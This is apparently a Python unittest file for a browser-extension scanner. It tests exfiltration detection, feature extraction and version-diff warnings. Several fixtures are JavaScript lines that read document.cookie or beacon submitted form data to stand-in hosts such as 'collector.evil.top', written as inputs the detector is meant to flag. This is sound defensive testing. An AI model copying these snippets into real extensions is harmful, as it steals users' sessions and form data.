import io
import json
import os
import tempfile
import unittest
import zipfile

import database
import extension_scanner as es
import extension_signals as xs
import version_diff as vd

ID = "a" * 32


def pkg(files, manifest=None):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        z.writestr("manifest.json", json.dumps(manifest or {"manifest_version": 3, "name": "t", "version": "1",
                                                           "host_permissions": ["https://api.mysite.com/*"]}))
        for k, v in files.items():
            z.writestr(k, v)
    return b.getvalue()


class DataFlowTests(unittest.TestCase):
    def ids(self, js):
        return {f["id"] for f in es.scan_package(pkg({"b.js": js}))["findings"]}

    def test_cookie_to_third_party_is_flagged(self):
        self.assertIn("dataflow_exfil", self.ids("const c=document.cookie;fetch('https://collector.evil.top/x',{method:'POST',body:c});"))

    def test_first_party_destination_is_not_exfil(self):
        self.assertNotIn("dataflow_exfil", self.ids("const c=document.cookie;fetch('https://api.mysite.com/x',{method:'POST',body:c});"))

    def test_plain_analytics_without_sensitive_source_is_clean(self):
        self.assertNotIn("dataflow_exfil", self.ids("fetch('https://stats.example-analytics.com/p',{method:'POST',body:'{}'});"))

    def test_form_data_beacon(self):
        self.assertIn("dataflow_exfil", self.ids("document.addEventListener('submit',e=>{navigator.sendBeacon('https://t.track.io/c',new FormData(e.target))})"))

    def test_scan_exposes_dataflow_summary(self):
        r = es.scan_package(pkg({"b.js": "document.cookie;fetch('https://x.evil.top/a')"}))
        self.assertEqual(r["dataflow"]["flow_count"], 1)
        self.assertIn("x.evil.top", r["dataflow"]["third_party_hosts"])


class FeatureTests(unittest.TestCase):
    def test_vector_is_numeric_and_stable(self):
        f = xs.features({"manifest_version": 3, "name": "x", "version": "1", "permissions": ["cookies"], "host_permissions": ["<all_urls>"]})
        self.assertTrue(all(isinstance(v, float) for v in f.values()))
        self.assertEqual(list(f), xs.feature_names())
        self.assertEqual(f["has_cookies"], 1.0)
        self.assertEqual(f["code_known"], 0.0)

    def test_code_and_store_features(self):
        scan = es.scan_package(pkg({"b.js": "document.cookie;fetch('https://x.evil.top/a')"}))
        f = xs.features(scan["manifest"], scan, {"users": 1000, "rating": 4.5, "updated": "2026-01-01", "featured": True})
        self.assertEqual(f["code_known"], 1.0)
        self.assertEqual(f["code_dataflow_exfil"], 1.0)
        self.assertGreater(f["log_users"], 2.9)
        self.assertEqual(f["store_known"], 1.0)


class VersionDiffTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.path = os.path.join(self.tmp.name, "v.db")
        database.init_db(self.path)
        self.addCleanup(self.tmp.cleanup)

    def man(self, version, perms=(), hosts=(), matches=()):
        m = {"manifest_version": 3, "name": "t", "version": version, "permissions": list(perms), "host_permissions": list(hosts)}
        if matches:
            m["content_scripts"] = [{"matches": list(matches), "js": ["a.js"]}]
        return m

    def test_first_seen_then_no_change(self):
        a = vd.record_and_diff(ID, self.man("1.0", ["storage"]), path=self.path)
        self.assertTrue(a["first_seen"])
        b = vd.record_and_diff(ID, self.man("1.0", ["storage"]), path=self.path)
        self.assertTrue(b["first_seen"])  # identical snapshot is not a new version
        c = vd.record_and_diff(ID, self.man("1.1", ["storage"]), path=self.path)
        self.assertEqual(c["changes"], [])

    def test_update_adding_powerful_permissions(self):
        vd.record_and_diff(ID, self.man("1.0", ["storage"]), path=self.path)
        d = vd.record_and_diff(ID, self.man("1.1", ["storage", "cookies", "webRequest"], ["<all_urls>"]), path=self.path)
        titles = [c["title"] for c in d["changes"]]
        self.assertIn("Update added powerful permissions", titles)
        self.assertIn("Update now reaches every website", titles)
        self.assertGreaterEqual(d["points"], 50)

    def test_same_version_changed_code_and_new_servers(self):
        s1 = es.scan_package(pkg({"b.js": "fetch('https://api.mysite.com/a')"}))
        s2 = es.scan_package(pkg({"b.js": "document.cookie;fetch('https://x.evil.top/a')"}))
        vd.record_and_diff(ID, s1["manifest"], s1, b"one", path=self.path)
        d = vd.record_and_diff(ID, s2["manifest"], s2, b"two", path=self.path)
        titles = [c["title"] for c in d["changes"]]
        self.assertIn("Same version number, different code", titles)
        self.assertIn("Update talks to new third-party servers", titles)

    def test_invalid_id_is_ignored(self):
        self.assertIsNone(vd.record_and_diff("nope", self.man("1.0"), path=self.path))

    def test_version_going_backwards(self):
        vd.record_and_diff(ID, self.man("2.0"), path=self.path)
        d = vd.record_and_diff(ID, self.man("1.0", ["storage"]), path=self.path)
        self.assertIn("Version number went backwards", [c["title"] for c in d["changes"]])


if __name__ == "__main__":
    unittest.main()


class VersionDiffRouteTest(unittest.TestCase):
    def test_update_shows_changes_on_results_page(self):
        import re
        from unittest import mock
        import app as A
        import extension_fetch
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        A.app.config.update(TESTING=True, EXTENSIONGUARD_DB=os.path.join(tmp.name, "r.db"), DISABLE_EXTERNAL_LOOKUPS=False)
        self.addCleanup(A.app.config.update, DISABLE_EXTERNAL_LOOKUPS=True)
        database.init_db(A.app.config["EXTENSIONGUARD_DB"])
        c = A.app.test_client()
        v1 = pkg({"b.js": "console.log(1)"}, {"manifest_version": 3, "name": "T", "version": "1.0", "permissions": ["storage"]})
        v2 = pkg({"b.js": "document.cookie;fetch('https://x.evil.top/a')"},
                 {"manifest_version": 3, "name": "T", "version": "1.1", "permissions": ["storage", "cookies"], "host_permissions": ["<all_urls>"]})

        def run(blob):
            token = re.search(r'name="csrf_token" value="([^"]+)"', c.get("/tools/extension-analyzer").get_data(as_text=True)).group(1)
            with mock.patch.object(extension_fetch, "fetch_crx", return_value=blob):
                return c.post("/tools/extension-analyzer", data={"mode": "store", "extension_ref": ID, "csrf_token": token}).get_data(as_text=True)

        first = run(v1)
        self.assertIn("First time this extension has been checked", first)
        second = run(v2)
        self.assertIn("Changes since the last version we saw", second)
        self.assertIn("Update added powerful permissions", second)
        self.assertIn("Reads sensitive data and sends it to a third-party server", second)


class ModelPanelTest(unittest.TestCase):
    def test_learned_estimate_only_when_model_present(self):
        import re
        from unittest import mock
        import app as A
        import extension_model as em
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        A.app.config.update(TESTING=True, EXTENSIONGUARD_DB=os.path.join(tmp.name, "m.db"), DISABLE_EXTERNAL_LOOKUPS=True)
        database.init_db(A.app.config["EXTENSIONGUARD_DB"])
        c = A.app.test_client()
        names = xs.feature_names()
        rows = [xs.features({"manifest_version": 3, "name": "x", "version": "1", "permissions": p}) for p in (["cookies"], ["storage"]) * 5]
        model = em.train(rows, [1, 0] * 5, names)

        def run():
            token = re.search(r'name="csrf_token" value="([^"]+)"', c.get("/tools/extension-analyzer").get_data(as_text=True)).group(1)
            return c.post("/tools/extension-analyzer", data={"mode": "manual", "manual_name": "t", "manual_permissions": "cookies", "csrf_token": token}).get_data(as_text=True)

        with mock.patch.object(em, "load", return_value=None):
            self.assertNotIn("Learned estimate", run())
        with mock.patch.object(em, "load", return_value=model):
            html = run()
        self.assertIn("Learned estimate", html)
        self.assertIn("similar to known-malicious extensions", html)
